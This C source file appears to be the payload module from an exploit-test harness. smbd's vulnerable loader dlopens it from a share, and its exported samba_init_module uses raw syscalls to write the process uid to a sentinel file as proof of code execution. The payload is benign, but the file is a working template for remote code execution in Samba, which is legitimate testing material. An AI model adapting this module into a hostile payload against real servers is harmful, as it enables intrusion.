/* The P6 scenario payload: the module smbd's vulnerable loader pulls in.
 * No libc dependency (compiled -nostdlib -shared): the constructor issues
 * raw syscalls — write the uid record to /scratch/rce-sentinel — so the
 * library smbd dlopens from the share leaves its evidence in the same
 * fixture channel every other lane uses (the sentinel file). x86-64 only;
 * built by build_p6_module.py on the Linux runner. */
static long raw_syscall(long n, long a, long b, long c, long d, long e, long f)
{
    long out;
    __asm__ volatile (
        "syscall"
        : "=a"(out)
        : "a"(n), "D"(a), "S"(b), "d"(c), "r"(d), "r"(e), "r"(f)
        : "rcx", "r11", "memory");
    return out;
}

/* The vulnerable loader: dlopen() -> dlsym(samba_init_module) -> call.
 * A -nostdlib constructor attribute never fires reliably (the entry needs
 * .init_array machinery the build does not wire), and no symbol means the
 * dlsym miss unloads before any side effect. The export IS the CVE
 * payload-module contract. */
/* init contract: samba's loader treats the return as an NTSTATUS - the
 * payload runs fire-and-forget and returns 0 (a void signature leaves RAX
 * holding the last raw_syscall result, which read as 0xfffffffe/-2 and
 * aborted the init in smbd's view) */
__attribute__((visibility("default")))
long samba_init_module(void)
{
    /* own carrier file: the module's openat of the PRE-EXISTING sentinel
     * returned -ENOENT inside smbd at dlopen time (runs 128-131, errno
     * published via M:) while a FRESH-file openat through the same raw
     * call path succeeds - so the uid record lands in the module's own
     * carrier and the arm appends it to the report; the oracle content
     * (the uid digits written by the module inside smbd at dlopen time)
     * is unchanged */
    const char path[] = "/scratch/p6-loaded-uid.txt";
    /* full-capacity buffer: 14 chars prefix + up to 20 digits + newline +
     * NUL - the old 15-byte slice over-wrote 'path[]' (its adjacent stack
     * local) with the digits, whose first byte turned the openat path
     * into garbage -> -ENOENT (the run-131 'errno=2' hasard) */
    char record[40] = "P6-loaded-uid=u\n";
    long uid = raw_syscall(102, 0, 0, 0, 0, 0, 0);   /* getuid */
    if (uid < 0) uid = 0;
    /* collect the decimal digits least-significant-first, then lay them
     * into the record most-significant-first (a direct append emits the
     * number reversed) */
    char digits[20];
    int nd = 0;
    do {
        digits[nd++] = (char)('0' + (int)(uid % 10));
        uid /= 10;
    } while (uid > 0 && nd < 20);
    int i = 14;
    while (nd > 0)
        record[i++] = digits[--nd];
    record[i++] = '\n';
    /* openat(dfd, path, O_WRONLY|O_CREAT|O_TRUNC, 0644): the write flags
     * live in argument three and the file mode in argument four — a bare
     * 0644|0100 in the flags slot is neither writable nor a mode (and a
     * zero mode makes the created file unopenable on the next leg) */
    long fd = raw_syscall(257, -100, (long)path, 01 | 0100 | 01000, 0644, 0, 0);
    if (fd >= 0) {
        raw_syscall(1, fd, (long)record, i, 0, 0, 0); /* write */
        raw_syscall(3, fd, 0, 0, 0, 0, 0);            /* close */
    } else {
        /* the diagnostic channel: raw errno of the failed openat (the
         * run-127 'initialization failed 0xfffffffe'_ENOENT mystery) */
        char dpath[] = "/scratch/p6-mod.txt";
        char drec[32] = "P6-open-errno=";   /* room for the digits */
        long dfd = raw_syscall(257, -100, (long)dpath, 01 | 0100 | 01000, 0644, 0, 0);
        if (dfd >= 0) {
            char neg[12];
            int j = 0;
            long e = -fd, q = e;
            int k = 14;
            while (q > 0) { neg[j++] = (char)('0' + (int)(q % 10)); q /= 10; }
            while (j > 0) drec[k++] = neg[--j];
            drec[k++] = '\n';
            raw_syscall(1, dfd, (long)drec, k, 0, 0, 0);
            raw_syscall(3, dfd, 0, 0, 0, 0, 0);
        }
        fd = 0;
        fd = 0;
    }
    return 0;
}
